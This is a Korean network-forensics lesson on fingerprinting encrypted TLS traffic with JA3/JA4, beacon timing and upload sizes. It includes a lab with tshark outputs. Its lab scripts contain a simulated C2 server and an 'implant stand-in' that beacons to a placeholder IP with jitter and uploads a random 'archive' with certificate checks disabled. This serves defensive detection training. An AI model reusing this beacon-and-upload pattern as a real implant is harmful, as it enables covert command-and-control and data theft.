---
title: "5.3강 — 암호화된 트래픽 프로파일링: JA3·JA4 지문, 크기와 타이밍, 인증서 기록"
tags:
  - training
  - network-forensics
  - tls
  - ja3
  - ja4
---

# 5.3강 — 암호화된 트래픽 프로파일링: JA3·JA4 지문, 크기와 타이밍, 인증서 기록 { #tls-profiling }

!!! abstract "이번 회차의 범위"
    - Client Hello로 **프로그램을 알아보는** 원리와 한계
    - **JA3·JA3S**: 만드는 법, 쓰는 법, 그리고 **[변경됨]** Chrome의 확장 순서 무작위화 이후의 한계
    - **JA4**: `t13d3112h2_...` 형식 읽기, JA4+ 계열(JA4S, JA4H, JA4X 등)과 라이선스
    - 내용 없이 **크기와 시간**&#8203;으로 읽기: 주기적 신호(비콘), 업로드 비대칭, Keep-Alive와 HTTP/2 때문에 생기는 함정, TLS 레코드 크기
    - HTTPS와 프록시: CONNECT, 투명 프록시와 SNI, TLS 가로채기
    - DNS·NetFlow와 엮기, Zeek `ssl.log`·`x509.log`로 인증서 기록 남기기
    - 실습: 두 PC의 1분짜리 캡처에서 JA4로 프로그램을 묶고, 수상한 지문의 **주기**&#8203;와 **업로드량**&#8203;을 재고, Keep-Alive와 HTTP/2의 레코드 모양을 비교하기(직접 실행)

!!! note "실습 환경과 표기"
    5.2강과 같은 루프백 실험 환경(MTU 1500, 오프로드 끔)에서 Go 1.24 서버 두 개와 파이썬 3.13 TLS 서버 하나를 띄우고, curl 8.5.0(OpenSSL 3.0.13), 파이썬 3.13 `urllib`(OpenSSL 3.5.9), Node.js 22(OpenSSL 3.5.9), Go 1.24 클라이언트로 접속했어요. 분석은 tshark 4.2.2(JA3·JA4 필드 내장)와 Zeek 9.0.1(Docker 이미지)로 했습니다. **(직접 실행 결과)**&#8203;는 2026-12-14 오전(KST)에 얻었어요. 사례는 **(가상 사례)**&#8203;이고, 이름·주소는 지어낸 것이에요. 인증서는 5.2강에서 만든 것을 그대로 썼어요.

## 1. 상황: 다른 PC에도 같은 프로그램이 있을까 { #situation }

**(가상 사례)** 5.2강에서 `FIN-WS07`(`10.10.6.41`)이 `192.0.2.77:8443`에 접속하는 수상한 프로그램을 찾았어요. 보안팀장이 두 가지를 물어요.

1. "다른 PC에도 같은 프로그램이 도는지 알 수 있나? 공격자가 서버 IP를 바꾸면 IP로는 못 찾을 텐데."
2. "얼마나 가져갔는지 알 수 있나? 내용은 암호화돼 있다며."

둘 다 **내용을 보지 않고** 답해야 해요. 첫 질문은 Client Hello로 만든 **지문(JA3·JA4)**, 두 번째는 **크기와 시간**&#8203;으로 접근해요. 실습에서는 `10.10.6.41`과 다른 직원 PC `10.10.6.52`의 1분짜리 캡처를 써요.

## 2. 왜 Client Hello가 지문이 될까 { #why-fingerprint }

5.2강에서 봤듯이 Client Hello에는 **버전, 암호 스위트 목록과 순서, 확장 목록과 순서, 키 교환 그룹, 서명 방식** 등이 들어 있어요. 이 값들은 사람이 매번 고르는 게 아니라 **TLS 라이브러리와 그 설정**&#8203;이 정해요. 그래서 같은 프로그램은 어느 PC에서, 어느 서버로 접속하든 거의 같은 Client Hello를 보내요.

**비유: 필체.** 편지 내용(암호화된 데이터)을 못 읽어도, 봉투에 쓴 **글씨체**&#8203;를 보면 같은 사람이 쓴 편지들을 모을 수 있어요.

**비유가 안 맞는 곳.** 지문이 알려 주는 건 "어떤 **라이브러리와 설정**"이지, "어떤 **프로그램**"이 아니에요. 같은 OpenSSL을 기본 설정으로 쓰는 프로그램 수백 개는 같은 지문을 가질 수 있어요. 반대로 같은 프로그램도 버전이 바뀌거나 접속 방식(이름 대 IP, HTTP/2 여부)이 달라지면 지문이 바뀌어요. 지문은 **묶고 좁히는 도구**&#8203;이지, 그것만으로 "악성"이라고 판정하는 도구가 아니에요.

## 3. JA3와 JA3S { #ja3 }

### 3.1 만드는 법 { #ja3-how }

**JA3**&#8203;는 2017년 Salesforce 보안팀이 공개한 방법이에요. Client Hello에서 다섯 가지 값을 10진수로 뽑아 쉼표로 잇고, 그 문자열의 **MD5**&#8203;를 지문으로 써요.

```text
TLS버전,암호스위트들,확장들,타원곡선(그룹)들,곡선점형식들
예: 771,53-47-49171,65281-11-10-35-22-23-13,29-23-30-24-25,0-1-2
```

- 목록 안의 값은 `-`로 잇고, **나온 순서 그대로** 써요.
- GREASE 값(5.2강 4.3절)은 빼요.
- 결과: `c1bc1dac2863aa95019c8a57faea76f8` 같은 32글자.

**JA3S**&#8203;는 서버 쪽이에요. Server Hello의 `버전,고른 암호 스위트,확장들`로 만들어요. 서버의 답은 클라이언트가 무엇을 제안했느냐에 따라 달라지므로, **같은 서버라도 클라이언트마다 JA3S가 다를 수 있어요**(9.5절). 그래서 JA3S는 보통 **JA3와 짝으로** 써요. "이 클라이언트 지문이 이 서버 지문을 만났다"는 조합은 꽤 특이해요.

### 3.2 [변경됨] JA3의 한계 { #ja3-limits }

- **확장 순서 무작위화.** Chrome은 2023년 1월(Chrome 108~110 무렵)부터 Client Hello의 **확장 순서를 연결마다 섞어요.** 순서를 그대로 쓰는 JA3는 Chrome 연결마다 다른 값이 나와, 가장 흔했던 Chrome JA3 값이 사실상 사라졌어요. Chromium 기반 브라우저(Edge 등)도 같아요.
- **라이브러리 공유.** 같은 라이브러리를 쓰는 정상 프로그램과 악성코드가 같은 JA3를 가질 수 있어요. 공격자가 흔한 라이브러리(예: Windows의 기본 TLS)를 쓰면 일반 프로그램 속에 섞여요.
- **흉내 내기.** 특정 브라우저의 Client Hello를 똑같이 흉내 내는 라이브러리가 공개돼 있어요. 지문만 믿으면 속을 수 있어요.
- **읽을 수 없는 값.** MD5 결과만 봐서는 무엇이 다른지 알 수 없어요. 원래 문자열(`ja3_full`)을 같이 남겨 두면 좋아요.

## 4. JA4 { #ja4 }

### 4.1 형식 읽기 { #ja4-format }

**JA4**&#8203;는 JA3를 만든 사람 중 한 명이 2023년 FoxIO에서 공개한 후속 방식이에요. `a_b_c` 세 부분으로 되어 있고, 특히 **a 부분은 사람이 읽을 수 있어요.**

실습의 수상한 프로그램 지문 `t12i030700_41263b5a2188_36cef8aed422`를 풀어 볼게요.

| 부분 | 값 | 뜻 |
| --- | --- | --- |
| a: 전송 | `t` | TCP(`q`=QUIC, `d`=DTLS) |
| a: 버전 | `12` | 지원하는 가장 높은 TLS 버전(1.2) |
| a: SNI | `i` | SNI 없음, 즉 IP로 접속(`d`=도메인 이름 있음) |
| a: 스위트 수 | `03` | 암호 스위트 3개 |
| a: 확장 수 | `07` | 확장 7개 |
| a: ALPN | `00` | ALPN 없음(`h2`면 `h2`, `http/1.1`이면 `h1`) |
| b | `41263b5a2188` | 암호 스위트 목록을 **정렬**&#8203;해서 만든 SHA-256의 앞 12글자 |
| c | `36cef8aed422` | 확장 목록(SNI·ALPN 제외)을 **정렬**&#8203;하고 서명 방식을 붙여 만든 SHA-256의 앞 12글자 |

JA3와 달리 목록을 **정렬**&#8203;하기 때문에 Chrome처럼 확장 순서를 섞어도 값이 같아요. 그리고 a 부분만 봐도 "TLS 1.2 이하만 아는, IP로 접속하는, 스위트가 3개뿐인, ALPN 없는 클라이언트"라는 걸 바로 알 수 있어요. 일반 브라우저는 `t13d15..h2` 같은 모양이라 눈에 확 띄어요.

부분별로 따로 검색할 수도 있어요. 예를 들어 **b와 c가 같고 a만 다르면**, 같은 라이브러리·설정인데 접속 방식(이름 대 IP, ALPN)만 다른 경우예요(9.4절).

### 4.2 JA4+ 계열과 라이선스 { #ja4-plus }

JA4는 TLS 클라이언트 외에도 여러 지문의 묶음(**JA4+**)으로 확장됐어요.

| 이름 | 대상 |
| --- | --- |
| JA4 | TLS 클라이언트 |
| JA4S | TLS 서버 응답 |
| JA4H | HTTP 클라이언트(머리글 구성) |
| JA4X | X.509 인증서(만든 방식) |
| JA4SSH | SSH 트래픽 |
| JA4T / JA4TS | TCP 클라이언트·서버(창 크기, 옵션) |
| JA4L | 지연 시간(거리 추정) |

**[주의] 라이선스.** **JA4(TLS 클라이언트)는 BSD 3-Clause**&#8203;로 JA3와 같은 오픈소스예요. 나머지 **JA4+는 FoxIO License 1.1**&#8203;이라, 내부 업무와 연구에는 자유롭게 쓸 수 있지만 **상용 제품에 넣어 파는 건** 별도 라이선스가 필요해요. 회사 도구에 붙이기 전에 확인하세요.

### 4.3 도구 지원 { #ja4-tools }

- **Wireshark·tshark**: 이 실습의 tshark 4.2.2에 `tls.handshake.ja3`, `ja3_full`, `ja3s`, `ja4` 필드가 내장돼 있어요(직접 확인).
- **Zeek**: 기본 `ssl.log`에는 지문이 없고, JA3·JA4 패키지를 설치해야 필드가 생겨요. 이 실습에서는 패키지를 설치하지 않고 tshark로 계산했어요.
- **Arkime, Suricata** 같은 NSM 도구도 JA3·JA4를 기록할 수 있어요. 지문의 진짜 힘은 **수집할 때 계산해서 오래 남겨 두는 것**&#8203;이에요. 사건이 터진 뒤 "이 지문이 지난 석 달 동안 어디에 있었나"를 바로 물을 수 있으니까요.

## 5. 크기와 시간으로 읽기 { #size-and-timing }

### 5.1 주기적 신호(비콘) { #beacon }

악성코드는 보통 **정해진 간격**&#8203;으로 서버에 "명령 있나요?"를 물어요. 간격에 무작위 흔들림(**지터**)을 넣어도, 연결 시각의 간격을 나열하면 **평균 주변에 모여** 있어요. 요청·응답 크기도 매번 거의 같아요. 사람이 쓰는 브라우저는 간격과 크기가 들쭉날쭉해요.

### 5.2 업로드 비대칭 { #asymmetry }

일반 웹 사용은 **받는 양이 보내는 양보다 훨씬 많아요.** 그래서 **보낸 바이트가 받은 바이트보다 크게 많은 연결**&#8203;은 업로드예요. 정상 업로드(메일 첨부, 클라우드 저장소)도 있지만, 수상한 지문과 겹치면 **유출량 추정**&#8203;의 근거가 돼요. TLS 오버헤드(핸드셰이크 수 KB, 레코드당 수십 바이트)를 빼면 실제 데이터 양에 가까워져요.

### 5.3 함정: Keep-Alive와 HTTP/2 { #keepalive-h2 }

크기로 판단할 때 조심할 점이 있어요.

- **Keep-Alive**: HTTP/1.1은 한 TCP·TLS 연결로 **여러 요청·응답**&#8203;을 주고받아요. TLS 핸드셰이크는 수천 바이트가 들기 때문에 연결을 재사용하는 이득이 커요. 그 결과 "연결 하나 = 요청 하나"가 아니에요. 그래도 HTTP/1.1은 요청과 응답이 **차례로** 오가서, 레코드 크기의 반복 무늬로 요청 수를 짐작할 수 있는 경우가 많아요(9.9절).
- **HTTP/2**: 한 연결 안에 **여러 스트림을 동시에** 섞어 보내요(동시 스트림 수는 서버 설정, 흔히 100 이상). 머리글도 압축(HPACK)되고, 제어 프레임(SETTINGS, WINDOW_UPDATE 등)도 섞여요. 그래서 레코드 크기만으로 요청 하나하나를 구분하기가 훨씬 어려워요.
- **HTTP/3(QUIC)**: UDP 443을 써요. TCP 기반 도구와 필터(`tcp port 443`)로는 **아예 안 잡혀요**(10절).

### 5.4 TLS 레코드 크기 { #record-size }

TLS 레코드 하나에 담을 수 있는 평문은 최대 **16 KB(16,384바이트)**&#8203;예요. 큰 파일을 받으면 16 KB짜리 레코드가 줄지어 나와요. 레코드 길이에서 AEAD 오버헤드(TLS 1.3 AES-GCM이면 태그 16 + 내용 종류 1 = 17바이트)를 빼면 평문 크기를 꽤 정확히 알 수 있어요(5.1강 8.5절).

## 6. HTTPS와 프록시 { #proxy }

1부에서 본 웹 프록시는 HTTPS를 다루는 방식이 HTTP와 달라요.

- **명시적 프록시 + CONNECT.** 클라이언트가 프록시에 `CONNECT www.shop.example:443`을 보내면, 프록시는 TCP 터널만 열어 주고 그 안의 TLS는 건드리지 않아요. 프록시 로그에는 **호스트 이름과 포트, 주고받은 바이트 수, 시간**&#8203;만 남고 URL·머리글·내용은 없어요(1.3강의 `CONNECT`와 `TCP_TUNNEL`).
- **투명 프록시.** 클라이언트는 프록시를 모르고, 방화벽이 443 트래픽을 프록시로 돌려요. 평문 HTTP라면 Host 머리글을 보면 되지만, HTTPS는 암호화돼 있으니 **Client Hello의 SNI**&#8203;로 목적지를 판단해요. Squid의 **peek and splice** 기능이 이 방식으로, Client Hello(필요하면 Server Hello)를 엿본 뒤 그대로 통과시킬지(splice), 가로챌지(bump), 막을지 정해요.
- **가로채기(bump, MITM).** 프록시가 목적지 이름으로 **인증서를 즉석에서 만들어** 클라이언트에 내밀고, 자기는 진짜 서버와 따로 TLS를 맺어요. 클라이언트가 회사의 프록시 CA를 신뢰하도록 설정돼 있어야 해요. 그러면 프록시가 HTTP처럼 URL과 내용을 기록할 수 있어요. 자세한 건 5.7강에서 다뤄요.

**[주의]** TLS 가로채기는 기술적으로 중간자 공격과 같아요. 나라·회사·계약에 따라 **불법이거나 규정 위반**&#8203;일 수 있으니, 실제로 도입하거나 실험하기 전에 법무 검토를 받으세요.

## 7. DNS·NetFlow와 엮기 { #correlate }

암호화된 연결 하나를 이해하려면 앞뒤의 다른 기록을 붙여야 해요.

- **DNS**: 사용자가 `https://www.shop.example`을 열면 먼저 DNS 조회가 일어나고, 곧바로 그 IP의 443으로 연결해요. 연결 직전의 DNS 응답을 붙이면 NetFlow처럼 **이름이 없는 기록**&#8203;에도 이름을 달 수 있어요. 물론 서버가 다른 이름의 인증서를 내밀 수도 있으니 SNI·인증서와 대조해요.
- **NetFlow**: 핸드셰이크 이후는 어차피 불투명하니, 전체 패킷을 오래 보관하지 못하는 곳에서는 플로우가 **크기·시간·방향**&#8203;을 싸게 남겨 줘요(3부). JA4를 함께 남기는 센서가 있다면 금상첨화예요.
- **호스트 이름은 여기저기 있어요.** DNS뿐 아니라 SNI, 인증서 SAN, 프록시 CONNECT, HTTP Host(평문일 때)에도 있어요. 이름 하나로 여러 기록을 잇는 습관을 들이세요.

## 8. 인증서 기록 남기기 { #cert-logging }

TLS 1.2 이하에서는 인증서가 평문으로 지나가니, 모든 인증서의 **주체, SAN, 발급자, 일련번호, 유효 기간, 지문**&#8203;을 기록해 두면 나중에 비교·검색할 수 있어요.

- **Zeek**: `ssl.log`(연결마다 버전, 암호 스위트, 곡선, SNI, 성공 여부, 인증서 지문 목록)와 `x509.log`(인증서마다 필드와 지문)를 자동으로 남겨요. 같은 인증서는 기본적으로 한 번만 기록하고, 연결은 `ssl.log`의 지문으로 이어요. 파일 추출 기능으로 인증서 파일 자체를 저장할 수도 있어요.
- **NetworkMiner**: 다른 파일처럼 인증서를 `.cer`로 꺼내 줘요(4.3강).
- **TLS 1.3**&#8203;에서는 인증서가 안 보이니 이 기록이 비어요. 5.2강 7절의 대안(SNI + CT 로그 등)을 써요.

## 9. 실습: 두 PC의 1분 { #lab }

### 9.1 실습 데이터 { #lab-data }

5.2강의 인증서와 같은 방식(루프백 주소)으로 서버 세 개와 클라이언트 다섯 종류를 돌렸어요. Go 프로그램은 5.2강과 거의 같아서, 이번에 새로 쓴 것만 보여요.

??? example "c2srv53.py, imp53.py — 수상한 서버와 프로그램"
    ```python
    #!/usr/bin/env python3
    """Stand-in for the suspicious HTTPS server: TLS 1.2 only, RSA certificate, answers GET /cfg and
    accepts POST /up. Usage: c2srv53.py <ip> <port> <cert> <key>"""
    import ssl, sys, socketserver

    class H(socketserver.StreamRequestHandler):
        def handle(self):
            head = b""
            while not head.endswith(b"\r\n\r\n"):
                c = self.rfile.read(1)
                if not c:
                    return
                head += c
            n = 0
            for line in head.split(b"\r\n"):
                if line.lower().startswith(b"content-length:"):
                    n = int(line.split(b":")[1])
            body = self.rfile.read(n) if n else b""
            reply = b"sleep=6;jitter=1" if head.startswith(b"GET") else b"ok %d" % len(body)
            self.wfile.write(b"HTTP/1.1 200 OK\r\nContent-Length: %d\r\nConnection: close\r\n\r\n" % len(reply) + reply)

    class S(socketserver.ThreadingTCPServer):
        allow_reuse_address = True
        def get_request(self):
            sock, addr = super().get_request()
            return ctx.wrap_socket(sock, server_side=True), addr

    ip, port, cert, key = sys.argv[1], int(sys.argv[2]), sys.argv[3], sys.argv[4]
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.maximum_version = ssl.TLSVersion.TLSv1_2
    ctx.set_ciphers("ALL:@SECLEVEL=0")
    ctx.load_cert_chain(cert, key)
    S((ip, port), H).serve_forever()
    ```

    ```python
    #!/usr/bin/env python3
    """Implant stand-in: checks in every ~6 s (+/-1 s jitter), then uploads one archive.
    Usage: imp53.py <ip> <port> <beacons> <upload_bytes>"""
    import socket, ssl, sys, time, random
    ip, port, n, up = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), int(sys.argv[4])
    rnd = random.Random(53)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ctx.maximum_version = ssl.TLSVersion.TLSv1_2
    ctx.set_ciphers("AES256-SHA:AES128-SHA:ECDHE-RSA-AES128-SHA")

    def call(req: bytes):
        with socket.create_connection((ip, port), source_address=("10.10.6.41", 0)) as raw:
            with ctx.wrap_socket(raw, server_hostname=None) as s:
                s.sendall(req)
                while s.recv(65536):
                    pass

    for i in range(n):
        call(f"GET /cfg?id=FIN-WS07&seq={i} HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: Mozilla/5.0\r\n\r\n".encode())
        time.sleep(6 + rnd.uniform(-1, 1))
    blob = bytes(rnd.getrandbits(8) for _ in range(up))         # stands in for an encrypted archive
    call(f"POST /up?id=FIN-WS07&name=b27.bin HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: Mozilla/5.0\r\n"
         f"Content-Length: {len(blob)}\r\n\r\n".encode() + blob)
    ```

??? example "py53.py, node53.js, cli53.go, srv53.go — 정상 클라이언트와 서버"
    ```python
    #!/usr/bin/env python3
    """An 'update checker' written with Python's urllib. Usage: py53.py <url> <cafile> <src_ip>"""
    import ssl, sys, urllib.request, http.client
    src = sys.argv[3]
    ctx = ssl.create_default_context(cafile=sys.argv[2])
    class C(http.client.HTTPSConnection):
        def __init__(self, *a, **k):
            super().__init__(*a, source_address=(src, 0), context=ctx, **k)
    class H(urllib.request.HTTPSHandler):
        def https_open(self, req):
            return self.do_open(C, req)
    op = urllib.request.build_opener(H, urllib.request.ProxyHandler({}))
    print(op.open(sys.argv[1]).read().decode().strip())
    ```

    ```javascript
    // A Node.js client. Usage: node node53.js <url> <cafile> <src_ip>
    const https = require('https'), fs = require('fs');
    const [url, ca, src] = process.argv.slice(2);
    https.get(url, { ca: fs.readFileSync(ca), localAddress: src }, r => {
      let b = ''; r.on('data', d => b += d); r.on('end', () => console.log(r.statusCode, b.trim()));
    });
    ```

    ```go
    // cli53: Go client that makes several requests over one connection (keep-alive / HTTP/2).
    // Usage: SRC=<ip> cli53 <url> <trust.pem> <count> <h2|h1>
    package main

    import (
    	"crypto/tls"
    	"crypto/x509"
    	"fmt"
    	"io"
    	"net"
    	"net/http"
    	"os"
    	"strconv"
    )

    func main() {
    	pool := x509.NewCertPool()
    	pem, _ := os.ReadFile(os.Args[2])
    	pool.AppendCertsFromPEM(pem)
    	n, _ := strconv.Atoi(os.Args[3])
    	d := &net.Dialer{LocalAddr: &net.TCPAddr{IP: net.ParseIP(os.Getenv("SRC"))}}
    	tr := &http.Transport{DialContext: d.DialContext, TLSClientConfig: &tls.Config{RootCAs: pool},
    		ForceAttemptHTTP2: os.Args[4] == "h2", MaxConnsPerHost: 1}
    	c := &http.Client{Transport: tr}
    	for i := 0; i < n; i++ {
    		r, err := c.Get(fmt.Sprintf("%s?page=%d", os.Args[1], i))
    		if err != nil {
    			fmt.Println("error:", err)
    			os.Exit(1)
    		}
    		b, _ := io.ReadAll(r.Body)
    		r.Body.Close()
    		fmt.Printf("%s %d bytes\n", r.Proto, len(b))
    	}
    }
    ```

    ```go
    // srv53: HTTPS server for the lab; /big returns 200 kB, everything else a short page.
    // Usage: srv53 <addr> <chain.pem> <key.pem> <maxver 12|13>
    package main

    import (
    	"bytes"
    	"crypto/tls"
    	"fmt"
    	"net/http"
    	"os"
    )

    func main() {
    	cert, err := tls.LoadX509KeyPair(os.Args[2], os.Args[3])
    	if err != nil {
    		panic(err)
    	}
    	max := uint16(tls.VersionTLS13)
    	if os.Args[4] == "12" {
    		max = tls.VersionTLS12
    	}
    	big := bytes.Repeat([]byte("0123456789abcdef"), 12800)
    	srv := &http.Server{
    		Addr:      os.Args[1],
    		TLSConfig: &tls.Config{Certificates: []tls.Certificate{cert}, MinVersion: tls.VersionTLS12, MaxVersion: max},
    		Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
    			if r.URL.Path == "/big" {
    				w.Write(big)
    				return
    			}
    			fmt.Fprintf(w, "hello from %s, you asked for %s\n", r.Host, r.URL.Path)
    		}),
    	}
    	panic(srv.ListenAndServeTLS("", ""))
    }
    ```

??? example "cap53.sh — 캡처 순서"
    ```sh
    #!/bin/sh
    # Lesson 5.3 capture: several kinds of client on two workstations, plus a beaconing implant and an upload.
    cd "$(dirname "$0")/.."
    unset http_proxy https_proxy HTTP_PROXY HTTPS_PROXY all_proxy ALL_PROXY
    ip link set lo mtu 1500; ethtool -K lo tso off gso off gro off >/dev/null 2>&1
    for a in 10.10.6.41 10.10.6.52 203.0.113.10 198.51.100.20 192.0.2.77; do ip addr add $a/32 dev lo 2>/dev/null; done
    grep -q shop.example /etc/hosts || printf "203.0.113.10 portal.corp.example\n198.51.100.20 shop.example\n198.51.100.20 www.shop.example\n" >> /etc/hosts
    P=pki
    go/srv53 203.0.113.10:443 $P/portal.pem $P/portal.key 13 & S1=$!
    go/srv53 198.51.100.20:443 $P/shop-chain.pem $P/shop.key 12 & S2=$!
    python3 scripts/c2srv53.py 192.0.2.77 8443 $P/c2.pem $P/c2.key & S3=$!
    sleep 1
    tcpdump -q -i lo -s 0 -w tls53.pcap 'tcp port 443 or tcp port 8443' 2>/dev/null & T=$!
    sleep 1
    python3 scripts/imp53.py 192.0.2.77 8443 10 1500000 & I=$!          # runs in the background ~65 s
    for ws in 10.10.6.41 10.10.6.52; do
      curl -s --interface $ws --cacert $P/trust.pem https://portal.corp.example/home >/dev/null
      curl -s --interface $ws --cacert $P/trust.pem https://www.shop.example/basket >/dev/null
      python3 scripts/py53.py https://www.shop.example/update.json $P/trust.pem $ws >/dev/null
      node scripts/node53.js https://portal.corp.example/api/status $P/trust.pem $ws >/dev/null
      sleep 3
    done
    SRC=10.10.6.52 go/cli53 https://portal.corp.example/news $P/trust.pem 5 h1     # keep-alive, HTTP/1.1
    sleep 2
    SRC=10.10.6.52 go/cli53 https://portal.corp.example/news $P/trust.pem 5 h2     # HTTP/2, one connection
    sleep 2
    SRC=10.10.6.52 go/cli53 https://portal.corp.example/big $P/trust.pem 1 h2      # one 200 kB download
    wait $I
    sleep 1
    kill $T; sleep 1; kill $S1 $S2 $S3 2>/dev/null; wait 2>/dev/null
    ```

**(직접 실행 결과)**

```text
$ sha256sum tls53.pcap | cut -c1-16
804915c1091f8006
$ capinfos -c -a -e tls53.pcap | tail -3
Number of packets:   1863
First packet time:   2026-12-13 22:56:47.297511
Last packet time:    2026-12-13 22:57:50.399185
```

### 9.2 JA4로 프로그램 묶기 { #lab-group }

Client Hello마다 JA4와 SNI를 뽑아 출발지별로 셌어요.

**(직접 실행 결과)**

```text
$ tshark -r tls53.pcap -Y 'tls.handshake.type==1' -T fields -e ip.src -e tls.handshake.ja4 -e tls.handshake.extensions_server_name | sort | uniq -c | sort -k2,2 -k1,1nr
     11 10.10.6.41	t12i030700_41263b5a2188_36cef8aed422	
      1 10.10.6.41	t13d171100_ab0a1bf427ad_8e6e362c5eac	www.shop.example
      1 10.10.6.41	t13d3112h2_e8f1e7e78f70_b26ce05bbdd6	portal.corp.example
      1 10.10.6.41	t13d3112h2_e8f1e7e78f70_b26ce05bbdd6	www.shop.example
      1 10.10.6.41	t13d521100_b262b3658495_8e6e362c5eac	portal.corp.example
      2 10.10.6.52	t13d1311h2_f57a46bbacb6_e7c285222651	portal.corp.example
      1 10.10.6.52	t13d131000_f57a46bbacb6_e7c285222651	portal.corp.example
      1 10.10.6.52	t13d171100_ab0a1bf427ad_8e6e362c5eac	www.shop.example
      1 10.10.6.52	t13d3112h2_e8f1e7e78f70_b26ce05bbdd6	portal.corp.example
      1 10.10.6.52	t13d3112h2_e8f1e7e78f70_b26ce05bbdd6	www.shop.example
      1 10.10.6.52	t13d521100_b262b3658495_8e6e362c5eac	portal.corp.example
```

두 PC 모두에서 보이는 지문이 네 가지예요(`t13d3112h2`, `t13d171100`, `t13d521100`, 각각 같은 b·c). 이건 두 PC에 공통으로 깔린 프로그램(curl, 업데이트 확인 스크립트, Node.js 앱)이에요. `10.10.6.52`에만 있는 `t13d131000`·`t13d1311h2`는 그 PC에서만 쓰는 Go 프로그램이에요.

그리고 `10.10.6.41`에만 **11번** 나온 `t12i030700_...`이 있어요. TLS 1.2까지만, SNI 없이, 스위트 3개, ALPN 없음. 다른 PC 어디에도 없어요. 실제 조사라면 이 JA4로 **회사 전체 센서 기록을 검색**&#8203;해서 같은 지문이 있는 PC를 찾는 게 1번 질문의 답이에요. 목적지 IP가 바뀌어도 프로그램이 같으면 지문은 같아요.

### 9.3 수상한 지문 자세히 { #lab-implant }

**(직접 실행 결과)**

```text
$ tshark -r tls53.pcap -Y 'tls.handshake.type==1 && tcp.dstport==8443' -T fields -e tls.handshake.ja3_full -e tls.handshake.ja3 -e tls.handshake.ja4 | sort -u
771,53-47-49171,65281-11-10-35-22-23-13,29-23-30-24-25,0-1-2	c1bc1dac2863aa95019c8a57faea76f8	t12i030700_41263b5a2188_36cef8aed422
```

JA3 원문을 보면 버전 `771`(TLS 1.2), 스위트 `53-47-49171`(AES256-SHA, AES128-SHA, ECDHE-RSA-AES128-SHA), 확장 7개, 그룹 5개예요. JA4 a 부분 `t12i030700`과 정확히 맞아요. 보고서와 경보 규칙에는 MD5(JA3)만이 아니라 **원문과 JA4를 같이** 남기세요. 나중에 "어디가 달라서 다른 지문인지"를 바로 볼 수 있어요.

### 9.4 같은 라이브러리, 다른 지문 { #lab-same-lib }

`10.10.6.52`의 지문을 연결별로 펼쳐 봤어요.

**(직접 실행 결과)**

```text
$ tshark -r tls53.pcap -Y 'tls.handshake.type==1 && ip.src==10.10.6.52' -T fields -e tcp.stream -e tls.handshake.extensions_alpn_str -e tls.handshake.ja3 -e tls.handshake.ja4 -E occurrence=a -E aggregator=, | sort -u -k3
5	h2,http/1.1	0149f47eabf9a20d0893e2a44e5a6323	t13d3112h2_e8f1e7e78f70_b26ce05bbdd6
11	h2,http/1.1	ceb419f4203d3159e7a7cb3aa7efd5bd	t13d1311h2_f57a46bbacb6_e7c285222651
10		8bee49baa010986785a9e74d688ed7e9	t13d131000_f57a46bbacb6_e7c285222651
7		e8df55bdfa49d878dc07891c00a025ce	t13d171100_ab0a1bf427ad_8e6e362c5eac
8		944d1e1858cd278718f8a46b65d3212f	t13d521100_b262b3658495_8e6e362c5eac
```

- 7번(파이썬 `urllib`)과 8번(Node.js)은 **같은 OpenSSL 3.5.9**&#8203;를 쓰지만 지문이 달라요(`t13d1711`과 `t13d5211`, b도 달라요). 프로그램마다 **설정한 스위트 목록**&#8203;이 다르기 때문이에요. 지문은 라이브러리만이 아니라 설정까지 반영해요.
- 10번과 11번은 **같은 Go 프로그램**&#8203;인데, HTTP/2를 켰느냐(ALPN `h2,http/1.1`)만 달라요. JA4는 `t13d131000`과 `t13d1311h2`로 **a의 확장 수와 ALPN만 다르고 b·c는 같아요.** JA3는 완전히 다른 값이 됐어요. 이게 JA4를 부분별로 보는 이유예요.
- 5번(curl)은 지난 5.2강에서 이름으로 접속했을 때와 같은 지문이에요. 그때 IP로 접속한 curl은 `t13i3111h2`였어요. SNI가 빠지면 a의 `d`가 `i`로, 확장 수가 하나 줄어요.

### 9.5 JA3S는 짝으로 { #lab-ja3s }

**(직접 실행 결과)**

```text
$ tshark -r tls53.pcap -Y 'tls.handshake.type==2' -T fields -e ip.src -e tls.handshake.ciphersuite -e tls.handshake.ja3s | sort | uniq -c
     11 192.0.2.77	0xc013	ea77626064dd8665664fed2a8616402c
      2 198.51.100.20	0xc02b	174a48523e8f428b7e9132e81e6ccf9f
      2 198.51.100.20	0xc02b	c23237dbea656869600e48dfbd00ab7b
      7 203.0.113.10	0x1301	f4febc55ea12b31ae17cfb7e614afda8
```

`198.51.100.20`(같은 서버, 같은 설정)이 두 가지 JA3S를 냈어요. 고른 스위트(`0xc02b`)는 같지만, **클라이언트가 보낸 확장에 따라 서버가 돌려주는 확장이 달라졌기** 때문이에요. 그래서 JA3S 하나만으로 서버를 단정하지 말고, **JA3(또는 JA4)와 JA3S의 조합**&#8203;으로 보세요. 수상한 서버 `192.0.2.77`은 11번 모두 같은 조합이었어요.

### 9.6 주기 재기 { #lab-beacon }

수상한 JA4의 연결 시각과 간격을 나열했어요.

??? example "beat53.awk"
    ```awk
    # print each connection start and the gap since the previous one (input: epoch seconds per line)
    { t = $1; if (NR > 1) printf "%s  +%.1f s\n", strftime("%H:%M:%S", t, 1), t - p; else printf "%s\n", strftime("%H:%M:%S", t, 1); p = t }
    ```

**(직접 실행 결과)**

```text
$ tshark -r tls53.pcap -Y 'tls.handshake.type==1 && tls.handshake.ja4=="t12i030700_41263b5a2188_36cef8aed422"' -T fields -e frame.time_epoch | awk -f scripts/beat53.awk
22:56:47
22:56:53  +6.2 s
22:57:00  +6.8 s
22:57:06  +5.9 s
22:57:12  +6.4 s
22:57:19  +6.9 s
22:57:25  +6.0 s
22:57:32  +6.5 s
22:57:38  +6.5 s
22:57:45  +6.7 s
22:57:50  +5.1 s
```

